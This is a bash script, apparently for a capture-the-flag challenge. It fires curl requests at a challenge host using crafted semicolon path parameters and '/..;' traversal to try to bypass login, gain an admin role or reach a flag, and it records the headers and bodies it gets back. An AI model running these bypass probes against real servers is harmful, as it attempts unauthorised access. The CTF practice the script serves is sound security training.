#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34116}"
out_dir="$(cd "$(dirname "$0")" && pwd)/direct_semicolon"
mkdir -p "$out_dir"

paths=(
  "/login;name=auth"
  "/login;handler=component"
  "/login;name=auth;handler=component"
  "/login;handler=component;name=auth"
  "/login;component=auth;handler=component"
  "/login;name=auth;handler=component;role=admin"
  "/login;name=auth;handler=component;admin=true"
  "/login;name=auth;handler=component;debug=1"
  "/login;name=auth;handler=component;path=/flag"
  "/login;name=auth;handler=component;action=flag"
  "/login/..;name=auth;handler=component"
  "/assets/manual.css;name=auth;handler=component"
  "/assets/manual.css;name=auth;handler=component;role=admin"
  "/api/info;name=auth;handler=component"
  "/flag;name=auth;handler=component"
  "/;name=auth;handler=component"
)

{
  printf 'base=%s\n' "$base"
  i=0
  for p in "${paths[@]}"; do
    i=$((i + 1))
    body="$out_dir/$(printf '%02d' "$i").body"
    headers="$out_dir/$(printf '%02d' "$i").headers"
    code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' "$base$p" || true)"
    bytes="$(wc -c < "$body" | tr -d ' ')"
    printf '\n%-70s code=%s bytes=%s\n' "$p" "$code" "$bytes"
    awk 'BEGIN{IGNORECASE=1}/^(HTTP|Set-Cookie|Location|Content-Type|Content-Length)/{print}' "$headers"
    tr '\n' ' ' < "$body" | head -c 900
    printf '\n'
  done
} | tee "$out_dir/summary.txt"
